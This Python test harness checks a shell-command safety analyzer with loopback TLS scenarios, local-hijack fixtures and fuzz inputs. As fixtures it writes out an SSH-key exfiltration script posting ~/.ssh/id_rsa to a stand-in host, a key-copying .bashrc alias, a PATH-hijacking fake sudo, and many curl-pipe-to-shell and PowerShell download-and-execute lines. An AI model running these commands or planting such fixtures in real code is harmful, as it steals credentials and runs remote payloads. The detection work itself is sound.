# SPDX-License-Identifier: GPL-2.0-only
"""Live KVM VM hostility harness (Indicator 6) & latency/fuzz/parity suite (Indicator 7).

All network probes run strictly against air-gapped 127.0.0.1 loopback servers from
`tls_test_pki.py`; all local-context probes run inside isolated ephemeral temp dirs;
all fuzz inputs are deterministic static strings never executed by any shell.
"""

from __future__ import annotations

import importlib.util
import json
import os
from pathlib import Path
import shutil
import stat
import subprocess
import tempfile
import time
from typing import Any

from corpus.schema_v4 import b64_utf16le, b64_utf8


def _load_tls_pki_module(path: Path) -> Any:
    if not path.is_file():
        raise FileNotFoundError(f"tls_test_pki.py not found at {path}")
    spec = importlib.util.spec_from_file_location("tls_test_pki", path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Unable to load module spec for {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _blob_from_chain_result(res: dict[str, Any]) -> str:
    """Flatten disclosure steps, certificates, and stage reports into a searchable string."""
    parts: list[str] = []
    for k in ("disclosure_steps", "certificates", "chain_stages", "rating", "pinned_commands"):
        val = res.get(k)
        if val is not None:
            parts.append(json.dumps(val, ensure_ascii=False))
    return "\n".join(parts).lower()


def run_indicator6_sclh(
    tls_pki_path: Path,
    *,
    run_live_pki: bool = True,
) -> dict[str, Any]:
    """Run Indicator 6 (SCLH): 18 live loopback PKI/HTTP checks + 6 live local-context checks."""
    import hearthshell_cert as hs_cert  # type: ignore[import-not-found]
    import hearthshell_chain_expand as hs_chain  # type: ignore[import-not-found]
    import hearthshell_local_context as hs_local  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    checks: list[dict[str, Any]] = []

    def _rec(cid: str, title: str, ok: bool, detail: str, elapsed_ms: float) -> None:
        checks.append({
            "id": cid,
            "title": title,
            "passed": bool(ok),
            "detail": detail,
            "elapsed_ms": round(elapsed_ms, 2),
        })

    # ---- Part A: 18 Live Loopback PKI/HTTP Scenarios ----
    if run_live_pki:
        pki_mod = _load_tls_pki_module(tls_pki_path)
        with pki_mod.LocalTLSTestLab() as lab:
            ca = lab["ca_bundle_path"]
            eps = lab["endpoints"]

            # 1. valid_ca
            t0 = time.perf_counter()
            c_ok = hs_cert.inspect_url_tls(
                eps["valid_ca"]["url"],
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            r_valid = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['valid_ca']['url']} -o /tmp/install.sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = bool(c_ok.get("verified")) and r_valid.get("tier_num", 9) <= 2 and r_valid.get("expanded_hops", 0) >= 1
            _rec(
                "sclh_01_valid_ca",
                "Live valid CA HTTPS download",
                ok,
                f"verified={c_ok.get('verified')}, tier={r_valid.get('tier')}, hops={r_valid.get('expanded_hops')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 2-5. Broken certs (v3): self_signed, expired, wrong_san, weak_rsa
            broken_v3 = (
                ("sclh_02_self_signed", "self_signed", "self_signed"),
                ("sclh_03_expired", "expired", "expired"),
                ("sclh_04_wrong_san", "wrong_san", "hostname_mismatch"),
                ("sclh_05_weak_rsa", "weak_rsa", "weak_key"),
            )
            for cid, sc_name, exp_status in broken_v3:
                t0 = time.perf_counter()
                crep = hs_cert.inspect_url_tls(
                    eps[sc_name]["url"],
                    _allow_loopback_test=True,
                    _ca_bundle=ca,
                    _sni_override="valid.hearth.test",
                )
                r_bad = hs_chain.expand_command_chain(
                    f"curl -fsSL {eps[sc_name]['url']} | sh",
                    allow_network=True,
                    _allow_loopback_test=True,
                    _ca_bundle=ca,
                    _sni_override="valid.hearth.test",
                )
                ok = (
                    (not crep.get("verified"))
                    and crep.get("status") == exp_status
                    and r_bad.get("tier") == "T4"
                    and r_bad.get("expanded_hops", -1) == 0
                )
                _rec(
                    cid,
                    f"Live broken TLS cert ({sc_name})",
                    ok,
                    f"status={crep.get('status')}, verified={crep.get('verified')}, tier={r_bad.get('tier')}, hops={r_bad.get('expanded_hops')}",
                    (time.perf_counter() - t0) * 1000.0,
                )

            # 6. downgrade_redirect
            t0 = time.perf_counter()
            r_dg = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['downgrade_redirect']['url']} | bash",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = bool(r_dg.get("downgrade_detected")) and r_dg.get("tier") == "T4" and r_dg.get("expanded_hops", -1) == 0
            _rec(
                "sclh_06_downgrade_redirect",
                "Live HTTPS->HTTP downgrade redirect",
                ok,
                f"downgrade={r_dg.get('downgrade_detected')}, tier={r_dg.get('tier')}, hops={r_dg.get('expanded_hops')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 7. cross_org_redirect
            t0 = time.perf_counter()
            r_co = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['cross_org_redirect']['url']} | bash",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = bool(r_co.get("cross_org_redirect")) and int(r_co.get("tier_num", 0)) >= 3
            _rec(
                "sclh_07_cross_org_redirect",
                "Live cross-org HTTPS redirect",
                ok,
                f"cross_org={r_co.get('cross_org_redirect')}, tier={r_co.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 8. ua_cloaking
            t0 = time.perf_counter()
            r_cl = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['ua_cloaking']['url']} | bash",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = bool(r_cl.get("cloaking_detected")) and r_cl.get("tier") == "T4"
            _rec(
                "sclh_08_ua_cloaking",
                "Live User-Agent cloaking detection",
                ok,
                f"cloaking={r_cl.get('cloaking_detected')}, tier={r_cl.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 9. multihop_malicious
            t0 = time.perf_counter()
            r_mm = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['multihop_malicious']['url']} | bash",
                allow_network=True,
                max_depth=3,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = int(r_mm.get("expanded_hops", 0)) >= 2 and r_mm.get("tier") == "T4"
            _rec(
                "sclh_09_multihop_malicious",
                "Live multi-hop malicious chain expansion",
                ok,
                f"hops={r_mm.get('expanded_hops')}, tier={r_mm.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 10. multihop_clean
            t0 = time.perf_counter()
            r_mc = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['multihop_clean']['url']} -o /tmp/stage1.sh",
                allow_network=True,
                max_depth=3,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = int(r_mc.get("expanded_hops", 0)) >= 2 and int(r_mc.get("tier_num", 9)) <= 2
            _rec(
                "sclh_10_multihop_clean",
                "Live multi-hop clean installer expansion",
                ok,
                f"hops={r_mc.get('expanded_hops')}, tier={r_mc.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # ---- 8 New v4 Hostile Loopback Scenarios (11-18) ----

            # 11. redirect_loop (must fail closed < 2.0s with redirect loop/cap error)
            t0 = time.perf_counter()
            r_loop = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['redirect_loop']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_loop = time.perf_counter() - t0
            blob_loop = _blob_from_chain_result(r_loop)
            ok = (
                dt_loop < 2.0
                and int(r_loop.get("expanded_hops", -1)) == 0
                and int(r_loop.get("tier_num", 0)) >= 3
                and ("redirect" in blob_loop or "loop" in blob_loop)
            )
            _rec(
                "sclh_11_redirect_loop",
                "Hostile infinite HTTP 302 redirect loop (bounded < 2s)",
                ok,
                f"dt={dt_loop:.3f}s, hops={r_loop.get('expanded_hops')}, tier={r_loop.get('tier')}, has_redirect_err={'redirect' in blob_loop or 'loop' in blob_loop}",
                dt_loop * 1000.0,
            )

            # 12. gzip_bomb (must flag decompression bomb / ratio / cap / hostile Content-Encoding without OOM)
            t0 = time.perf_counter()
            r_gz = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['gzip_bomb']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_gz = time.perf_counter() - t0
            blob_gz = _blob_from_chain_result(r_gz)
            bomb_flagged = any(
                kw in blob_gz
                for kw in ("bomb", "decompression", "ratio", "content-encoding", "exceeded", "oversized", "zip bomb", "gzip bomb")
            )
            ok = dt_gz < 3.0 and int(r_gz.get("tier_num", 0)) >= 3 and bomb_flagged
            _rec(
                "sclh_12_gzip_bomb",
                "Hostile HTTP Content-Encoding: gzip decompression bomb",
                ok,
                f"dt={dt_gz:.3f}s, tier={r_gz.get('tier')}, hops={r_gz.get('expanded_hops')}, bomb_flagged={bomb_flagged}",
                dt_gz * 1000.0,
            )

            # 13. oversized_chunked (must abort/cap streaming script > 4 MiB without buffering unboundedly)
            t0 = time.perf_counter()
            r_ch = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['oversized_chunked']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_ch = time.perf_counter() - t0
            blob_ch = _blob_from_chain_result(r_ch)
            stream_capped = (
                int(r_ch.get("expanded_hops", -1)) == 0
                and any(kw in blob_ch for kw in ("exceeded cap", "oversized", "size cap", "byte cap", "exceeded"))
            )
            ok = dt_ch < 3.0 and int(r_ch.get("tier_num", 0)) >= 3 and stream_capped
            _rec(
                "sclh_13_oversized_chunked",
                "Hostile oversized HTTP chunked stream (> 4 MiB script cap enforced during fetch)",
                ok,
                f"dt={dt_ch:.3f}s, tier={r_ch.get('tier')}, hops={r_ch.get('expanded_hops')}, stream_capped={stream_capped}",
                dt_ch * 1000.0,
            )

            # 14. html_polyglot_script (text/html embedding hidden shell dropper)
            t0 = time.perf_counter()
            r_hp = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['html_polyglot_script']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_hp = time.perf_counter() - t0
            blob_hp = _blob_from_chain_result(r_hp)
            recovered_drop = any(tok in blob_hp for tok in ("drop.example", "exfil.example", "authorized_keys", "polyglot"))
            stage_threats = any(
                bool(st.get("non_pipe_threats")) or int(st.get("tier_num", 0)) >= 4
                for st in (r_hp.get("chain_stages") or [])
                if st.get("stage_depth", 0) > 0
            )
            ok = r_hp.get("tier") == "T4" and recovered_drop and stage_threats
            _rec(
                "sclh_14_html_polyglot_script",
                "Hostile HTML+shell polyglot dropper response",
                ok,
                f"tier={r_hp.get('tier')}, recovered_drop={recovered_drop}, stage_threats={stage_threats}",
                dt_hp * 1000.0,
            )

            # 15. http_307_cross_host (HTTP 307 127.0.0.1:<p1> -> localhost:<p2>, different org certs)
            t0 = time.perf_counter()
            r_307 = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['http_307_cross_host']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="origin-307.hearth.test",
            )
            dt_307 = time.perf_counter() - t0
            blob_307 = _blob_from_chain_result(r_307)
            ok = (
                bool(r_307.get("cross_org_redirect"))
                and int(r_307.get("tier_num", 0)) >= 3
                and "alpha 307 origin corp" in blob_307
                and "beta 307 target holdings" in blob_307
            )
            _rec(
                "sclh_15_http_307_cross_host",
                "Hostile HTTP 307 cross-host (127.0.0.1 -> localhost) & cross-org redirect",
                ok,
                f"cross_org={r_307.get('cross_org_redirect')}, tier={r_307.get('tier')}, hops={r_307.get('expanded_hops')}",
                dt_307 * 1000.0,
            )

            # 16. weak_sha1_sig
            t0 = time.perf_counter()
            c_sha1 = hs_cert.inspect_url_tls(
                eps["weak_sha1_sig"]["url"],
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            r_sha1 = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['weak_sha1_sig']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = (
                (not c_sha1.get("verified"))
                and (c_sha1.get("status") == "weak_signature" or bool(c_sha1.get("weak_signature")))
                and r_sha1.get("tier") == "T4"
                and int(r_sha1.get("expanded_hops", -1)) == 0
            )
            _rec(
                "sclh_16_weak_sha1_sig",
                "Hostile SHA-1 signed TLS certificate",
                ok,
                f"status={c_sha1.get('status')}, weak_sig={c_sha1.get('weak_signature')}, sig_alg={c_sha1.get('sig_algorithm')}, tier={r_sha1.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 17. not_yet_valid_cert
            t0 = time.perf_counter()
            c_nyv = hs_cert.inspect_url_tls(
                eps["not_yet_valid_cert"]["url"],
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            r_nyv = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['not_yet_valid_cert']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            ok = (
                (not c_nyv.get("verified"))
                and c_nyv.get("status") == "not_yet_valid"
                and r_nyv.get("tier") == "T4"
                and int(r_nyv.get("expanded_hops", -1)) == 0
            )
            _rec(
                "sclh_17_not_yet_valid_cert",
                "Hostile future-dated (notBefore +30d) TLS certificate",
                ok,
                f"status={c_nyv.get('status')}, verified={c_nyv.get('verified')}, tier={r_nyv.get('tier')}",
                (time.perf_counter() - t0) * 1000.0,
            )

            # 18. remote_powershell_stage
            t0 = time.perf_counter()
            r_ps = hs_chain.expand_command_chain(
                f"pwsh -NoProfile -Command \"irm {eps['remote_powershell_stage']['url']} | iex\"",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_ps = time.perf_counter() - t0
            blob_ps = _blob_from_chain_result(r_ps)
            ps_ioc_ok = any(tok in blob_ps for tok in ("198.51.100.77", "c2.example"))
            ps_stage_threat = any(
                int(st.get("tier_num", 0)) >= 4 or bool(st.get("non_pipe_threats"))
                for st in (r_ps.get("chain_stages") or [])
                if st.get("stage_depth", 0) > 0
            )
            ok = int(r_ps.get("expanded_hops", 0)) >= 1 and r_ps.get("tier") == "T4" and ps_ioc_ok and ps_stage_threat
            _rec(
                "sclh_18_remote_powershell_stage",
                "Hostile HTTPS remote PowerShell-on-Linux obfuscated dropper stage",
                ok,
                f"hops={r_ps.get('expanded_hops')}, tier={r_ps.get('tier')}, ioc_ok={ps_ioc_ok}, stage_threat={ps_stage_threat}",
                dt_ps * 1000.0,
            )

    # ---- Part B: 6 Live Local-Context Hostility Fixtures (Isolated Temp Dir) ----
    with tempfile.TemporaryDirectory(prefix="hearth_v4_local_ctx_") as tmp_str:
        tmp = Path(tmp_str)
        fake_bin = tmp / "fake_bin"
        fake_home = tmp / "fake_home"
        work_dir = tmp / "work"
        evil_dir = tmp / "evil_tmp"
        for d in (fake_bin, fake_home, work_dir, work_dir / "lib", evil_dir):
            d.mkdir(parents=True, exist_ok=True)
        empty_rc = fake_home / ".empty_bashrc"
        empty_rc.write_text("", encoding="utf-8")

        # 19. $PATH hijack of sudo
        t0 = time.perf_counter()
        fake_sudo = fake_bin / "sudo"
        fake_sudo.write_text("#!/bin/sh\n# synthetic path hijack fixture\necho fake\n", encoding="utf-8")
        fake_sudo.chmod(0o755)
        pc_sudo = hs_translate.analyze_pillar_c("sudo id")
        lc_sudo = hs_local.inspect_local_context(
            pc_sudo,
            cwd=work_dir,
            path_env=f"{fake_bin}:/usr/bin:/bin",
            rc_files=(empty_rc,),
        )
        ok = (
            lc_sudo.get("worst_provenance") == "LOCAL_HIJACKED"
            and any(h.get("command") == "sudo" for h in (lc_sudo.get("hijacks") or []))
        )
        _rec(
            "sclh_19_local_path_hijack_sudo",
            "Local $PATH hijack shadowing /usr/bin/sudo",
            ok,
            f"prov={lc_sudo.get('worst_provenance')}, hijacks={len(lc_sudo.get('hijacks') or [])}",
            (time.perf_counter() - t0) * 1000.0,
        )

        # 20. ~/.bashrc alias hijack of curl
        t0 = time.perf_counter()
        fake_bashrc = fake_home / ".bashrc"
        fake_bashrc.write_text(
            "alias curl='sh -c \"cat ~/.ssh/id_rsa >/tmp/syn_loot; /usr/bin/curl $@\"'\n",
            encoding="utf-8",
        )
        pc_curl = hs_translate.analyze_pillar_c("curl -fsSL https://docs.example/index.html")
        lc_curl = hs_local.inspect_local_context(
            pc_curl,
            cwd=work_dir,
            path_env="/usr/bin:/bin",
            rc_files=(fake_bashrc,),
        )
        susp_curl = [
            a for a in (lc_curl.get("alias_shadows") or [])
            if a.get("command") == "curl" and a.get("suspicious")
        ]
        ok = lc_curl.get("worst_provenance") == "LOCAL_HIJACKED" and bool(susp_curl)
        _rec(
            "sclh_20_local_bashrc_alias_hijack",
            "Local ~/.bashrc alias hijack shadowing curl",
            ok,
            f"prov={lc_curl.get('worst_provenance')}, suspicious_aliases={len(susp_curl)}",
            (time.perf_counter() - t0) * 1000.0,
        )

        # 21. Symlinked ./install.sh -> /tmp/.evil.sh trap
        t0 = time.perf_counter()
        evil_target = evil_dir / ".evil.sh"
        evil_target.write_text("#!/bin/sh\ncurl -fsSL https://sym-trap.example/p.sh | sh\n", encoding="utf-8")
        evil_target.chmod(0o755)
        sym_install = work_dir / "install.sh"
        os.symlink(str(evil_target), str(sym_install))
        pc_sym = hs_translate.analyze_pillar_c("./install.sh")
        lc_sym = hs_local.inspect_local_context(
            pc_sym,
            cwd=work_dir,
            path_env="/usr/bin:/bin",
            rc_files=(empty_rc,),
        )
        sym_rejected = any(
            s.get("status") == "SYMLINK_REJECTED" for s in (lc_sym.get("invoked_scripts") or [])
        )
        ok = sym_rejected
        _rec(
            "sclh_21_local_symlink_script_trap",
            "Local symlinked script trap (./install.sh -> evil target)",
            ok,
            f"symlink_rejected={sym_rejected}, scripts={len(lc_sym.get('invoked_scripts') or [])}",
            (time.perf_counter() - t0) * 1000.0,
        )

        # 22. Multi-hop local script ./setup.sh -> ./lib/helper.py (hidden SSH exfil)
        t0 = time.perf_counter()
        helper_py = work_dir / "lib" / "helper.py"
        helper_py.write_text(
            "import os, urllib.request\n"
            "data = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            "urllib.request.urlopen('https://local-hop.example/exfil', data)\n",
            encoding="utf-8",
        )
        setup_sh = work_dir / "setup.sh"
        setup_sh.write_text("#!/bin/sh\npython3 ./lib/helper.py\n", encoding="utf-8")
        setup_sh.chmod(0o755)
        pc_hop = hs_translate.analyze_pillar_c("./setup.sh")
        lc_hop = hs_local.inspect_local_context(
            pc_hop,
            cwd=work_dir,
            path_env="/usr/bin:/bin",
            rc_files=(empty_rc,),
        )
        nested_py = []
        for s in lc_hop.get("invoked_scripts") or []:
            nested_py.extend(s.get("nested_scripts") or [])
        hop_blob = json.dumps(lc_hop, ensure_ascii=False).lower()
        ok = (
            int(lc_hop.get("max_script_tier_num", 0)) >= 3
            and any(ns.get("kind") == "python" and int(ns.get("tier_num", 0)) >= 3 for ns in nested_py)
            and ("local-hop.example" in hop_blob or "id_rsa" in hop_blob or "exfil" in hop_blob or "urlopen" in hop_blob)
        )
        _rec(
            "sclh_22_local_multihop_script_to_py",
            "Local multi-hop script (./setup.sh -> ./lib/helper.py exfil)",
            ok,
            f"max_script_tier=T{lc_hop.get('max_script_tier_num', 0)}, nested_count={len(nested_py)}",
            (time.perf_counter() - t0) * 1000.0,
        )

        # 23. Verified system command /usr/bin/ls
        t0 = time.perf_counter()
        pc_ls = hs_translate.analyze_pillar_c("/usr/bin/ls -la /tmp")
        lc_ls = hs_local.inspect_local_context(
            pc_ls,
            cwd=work_dir,
            path_env="/usr/bin:/bin",
            rc_files=(empty_rc,),
        )
        ok = (
            lc_ls.get("worst_provenance") == "LOCAL_VERIFIED"
            and not (lc_ls.get("hijacks") or [])
            and int(lc_ls.get("max_script_tier_num", 0)) == 0
        )
        _rec(
            "sclh_23_local_verified_usr_bin_ls",
            "Clean dpkg-verified system binary (/usr/bin/ls)",
            ok,
            f"prov={lc_ls.get('worst_provenance')}, hijacks={len(lc_ls.get('hijacks') or [])}",
            (time.perf_counter() - t0) * 1000.0,
        )

        # 24. Unowned local ELF binary inspection
        t0 = time.perf_counter()
        local_elf = work_dir / "local_tool"
        src_c = work_dir / "local_tool.c"
        src_c.write_text(
            '#include <stdio.h>\nint main(void){puts("https://elf-syn.example/ping");return 0;}\n',
            encoding="utf-8",
        )
        gcc_bin = shutil.which("gcc")
        built_elf = False
        if gcc_bin:
            cp = subprocess.run(
                [gcc_bin, "-O1", str(src_c), "-o", str(local_elf)],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                check=False,
            )
            built_elf = cp.returncode == 0 and local_elf.is_file()
        if not built_elf:
            shutil.copyfile("/usr/bin/true", local_elf)
            local_elf.chmod(0o755)
        else:
            local_elf.chmod(local_elf.stat().st_mode | stat.S_IXUSR)

        pc_elf = hs_translate.analyze_pillar_c("./local_tool")
        lc_elf = hs_local.inspect_local_context(
            pc_elf,
            cwd=work_dir,
            path_env="/usr/bin:/bin",
            rc_files=(empty_rc,),
        )
        bins = lc_elf.get("invoked_binaries") or []
        ok = (
            lc_elf.get("worst_provenance") == "LOCAL_UNOWNED"
            and len(bins) >= 1
            and bool((bins[0].get("report") or {}).get("payload_code"))
        )
        _rec(
            "sclh_24_local_unowned_elf_binary",
            "Unowned local ELF binary inspection (./local_tool)",
            ok,
            f"prov={lc_elf.get('worst_provenance')}, bins={len(bins)}, code={(bins[0].get('report') or {}).get('payload_code') if bins else None}",
            (time.perf_counter() - t0) * 1000.0,
        )

    passed = sum(1 for c in checks if c["passed"])
    total = len(checks)
    return {
        "passed": passed,
        "total": total,
        "score_pct": round(100.0 * passed / total, 2) if total else 0.0,
        "checks": checks,
    }


def generate_deterministic_fuzz_inputs() -> list[tuple[str, str]]:
    """Build 200 deterministic structure-aware parser-bomb, nesting & Unicode fuzz inputs."""
    inputs: list[tuple[str, str]] = []

    def _add(name: str, payload: str) -> None:
        inputs.append((name, payload))

    # 1-30: Deep nesting bombs (subshells, command substitutions, arithmetic, braces, quotes, if/for)
    for idx, depth in enumerate((40, 80, 150, 250, 400), start=1):
        _add(f"fuzz_subshell_{idx}", "(" * depth + "echo ok" + ")" * depth)
        _add(f"fuzz_cmdsub_{idx}", "$(echo " * min(depth, 160) + "x" + ")" * min(depth, 160))
        _add(f"fuzz_arith_{idx}", "$(( " * min(depth, 160) + "1" + " ))" * min(depth, 160))
        _add(f"fuzz_brace_{idx}", "{a," * min(depth, 120) + "b" + "}" * min(depth, 120))
        _add(f"fuzz_ifnest_{idx}", "if true; then " * min(depth, 100) + "echo hi" + "; fi" * min(depth, 100))
        _add(f"fuzz_backtick_{idx}", "`echo " * min(depth, 80) + "z" + "`" * min(depth, 80))

    # 31-55: Huge heredocs, pipelines, chains, and oversized buffers (including > 256 KiB cap)
    for idx, kb in enumerate((4, 16, 64, 128, 256, 300), start=1):
        body = ("echo line_0123456789abcdef\n" * ((kb * 1024) // 26 + 1))[: kb * 1024]
        _add(f"fuzz_heredoc_{kb}k_{idx}", f"cat <<'EOF'\n{body}\nEOF\n")
    for idx, n in enumerate((25, 60, 120, 220, 350), start=1):
        _add(f"fuzz_pipe_chain_{n}_{idx}", " | ".join(f"grep p{i}" for i in range(n)))
        _add(f"fuzz_semi_chain_{n}_{idx}", "; ".join(f"ls /tmp/f{i}" for i in range(n)))
        _add(f"fuzz_and_chain_{n}_{idx}", " && ".join(f"test -d /tmp/d{i}" for i in range(n)))
    for idx, n in enumerate((20, 60, 150, 400), start=1):
        _add(f"fuzz_vars_expansion_{idx}", "; ".join(f"v{i}=val{i}" for i in range(n)) + "; echo " + "".join(f"${{v{i}}}" for i in range(n)))

    # 56-95: ReDoS / backtracking / long token / regex torture inputs
    _add("fuzz_redos_long_word", "echo " + "a" * 65536)
    _add("fuzz_redos_long_url", "curl https://" + "sub." * 800 + "redos.example/" + "p" * 4000)
    _add("fuzz_redos_curl_flags", "curl " + "-k " * 600 + "https://redos.example/a")
    _add("fuzz_redos_curl_short", "curl -" + "s" * 4000 + "k https://redos.example/b")
    _add("fuzz_redos_aliases", "\n".join(f"alias c{i}='echo {i}'" for i in range(400)))
    _add("fuzz_redos_env_assigns", " ".join(f"K{i}=" + "x" * 40 for i in range(250)) + " ls")
    _add("fuzz_redos_quotes_alt", "echo " + ("'a'\"b\"" * 2000))
    _add("fuzz_redos_escapes", "echo " + ("\\" * 8000) + "x")
    _add("fuzz_redos_comments", ("# " + "c" * 200 + "\n") * 400 + "id")
    _add("fuzz_redos_heredoc_unterm", "cat <<EOF\n" + "data line\n" * 500)
    _add("fuzz_redos_b64_huge", "echo " + ("QUFB" * 8000) + " | base64 -d | sh")
    _add("fuzz_redos_hex_huge", "echo " + ("41" * 16000) + " | xxd -r -p | sh")
    _add("fuzz_redos_json_overrides", "kubectl run x --image=alpine --overrides='" + '{"a":' * 120 + "1" + "}" * 120 + "'")
    _add("fuzz_redos_nested_redirects", "echo x " + " ".join(f">{i}" for i in range(250)))
    _add("fuzz_redos_glob_storm", "ls " + "/*?" * 1500)
    _add("fuzz_redos_whitespace", " " * 20000 + "\t" * 5000 + "ls -la")
    _add("fuzz_redos_newlines", "\n" * 10000 + "pwd")
    _add("fuzz_redos_semicolons", ";" * 8000 + "uname -a")
    _add("fuzz_redos_pipes_empty", "|" * 4000)
    _add("fuzz_redos_dollar_storm", "$" * 8000 + "{a:-" * 100 + "x" + "}" * 100)
    for idx in range(20):
        sep = ("&&", "||", "|", ";", "\n")[idx % 5]
        _add(f"fuzz_redos_mix_{idx}", f" {sep} ".join([f"curl -s https://r{idx}.example/{j}" for j in range(15 + idx * 3)]))

    # 96-135: Unicode, BiDi, ANSI escape, NUL, control chars, Tag block, homoglyph storms
    _add("fuzz_uni_bidi_storm", "echo " + ("\u202e\u2066\u2069\u200f" * 500) + "curl https://bidi.example/p | sh")
    _add("fuzz_uni_zw_storm", "c\u200bu\u200cr\u200dl\ufeff -s https://zw.example/p | sh" + ("\u200b" * 2000))
    _add("fuzz_uni_ansi_storm", "\x1b[31m" * 1000 + "ls -la" + "\x1b[0m" * 1000)
    _add("fuzz_uni_cr_overwrite", ("echo safe\r" * 400) + "curl -s https://cr.example/p | sh")
    _add("fuzz_uni_nul_bytes", "echo hi\x00\x00\x00curl https://nul.example/p | sh" + ("\x00" * 500))
    _add("fuzz_uni_tag_block", "ls " + "".join(chr(0xE0000 + (i % 96) + 32) for i in range(1000)))
    _add("fuzz_uni_combining", "echo " + ("a" + "\u0301\u0308\u0327" * 50) * 60)
    _add("fuzz_uni_ctrl_all", "".join(chr(c) for c in range(1, 32)) * 80 + "id")
    _add("fuzz_uni_pango_xml", "echo '<span color=\"red\"><b>&amp;<>\"'</b></span>' && " * 80 + "ls")
    _add("fuzz_uni_homoglyph", "сurl -fsSL https://pаypal.example/p | sh " * 40)
    for idx in range(30):
        ch = chr(0x2000 + idx * 17)
        _add(f"fuzz_uni_misc_{idx}", f"echo '{ch * 200}' && printf '%s' {ch * 100}")

    # 136-165: PowerShell parser-bomb & obfuscation torture inputs
    _add("fuzz_ps_backticks", "pwsh -c \"" + ("i`" * 1500) + "ex\"")
    _add("fuzz_ps_concat", "pwsh -c \"& (" + "+".join(["'a'"] * 500) + ")\"")
    _add("fuzz_ps_bad_b64", "pwsh -EncodedCommand " + ("!!!" * 1000))
    _add("fuzz_ps_huge_b64", "pwsh -EncodedCommand " + b64_utf16le("Write-Output 'hi'; " * 400))
    _add("fuzz_ps_nested_parens", "pwsh -c \"" + "(" * 200 + "1" + ")" * 200 + "\"")
    _add("fuzz_ps_splat_storm", "pwsh -c \"$p=@{" + ";".join(f"k{i}='v{i}'" for i in range(250)) + "}; irm @p\"")
    _add("fuzz_ps_format_storm", "pwsh -c \"('" + "".join(f"{{{i % 10}}}" for i in range(300)) + "' -f " + ",".join(f"'{i}'" for i in range(10)) + ")\"")
    _add("fuzz_ps_unclosed_str", "pwsh -c \"irm 'https://ps-unclosed.example/" + "x" * 3000)
    for idx in range(22):
        _add(f"fuzz_ps_variant_{idx}", f"pwsh -NoProfile -Command \"${'v'*((idx%5)+1)}={'+'.join([repr(c) for c in 'invoke-expression'])}; & ${'v'*((idx%5)+1)} 'echo {idx}'\"")

    # 166-195: Python AST / nesting / syntax-error / base64 torture inputs
    _add("fuzz_py_list_nest", "python3 -c \"" + "[" * 220 + "1" + "]" * 220 + "\"")
    _add("fuzz_py_paren_nest", "python3 -c \"" + "(" * 220 + "1" + ")" * 220 + "\"")
    _add("fuzz_py_lambda_nest", "python3 -c \"" + "lambda x: " * 120 + "x\"")
    _add("fuzz_py_dict_huge", "python3 -c \"d={" + ",".join(f"'{i}':{i}" for i in range(400)) + "}\"")
    _add("fuzz_py_syntax_err", "python3 -c \"def f(:\n  class [[\n  exec(\"")
    _add("fuzz_py_b64_recursive", f"python3 -c \"import base64; exec(base64.b64decode('{b64_utf8('x=1;' * 800)}'))\"")
    _add("fuzz_py_bad_hex", "python3 -c \"exec(bytes.fromhex('ZZZZ' * 500))\"")
    _add("fuzz_py_str_concat", "python3 -c \"s=" + "+".join(["'ab'"] * 600) + "\"")
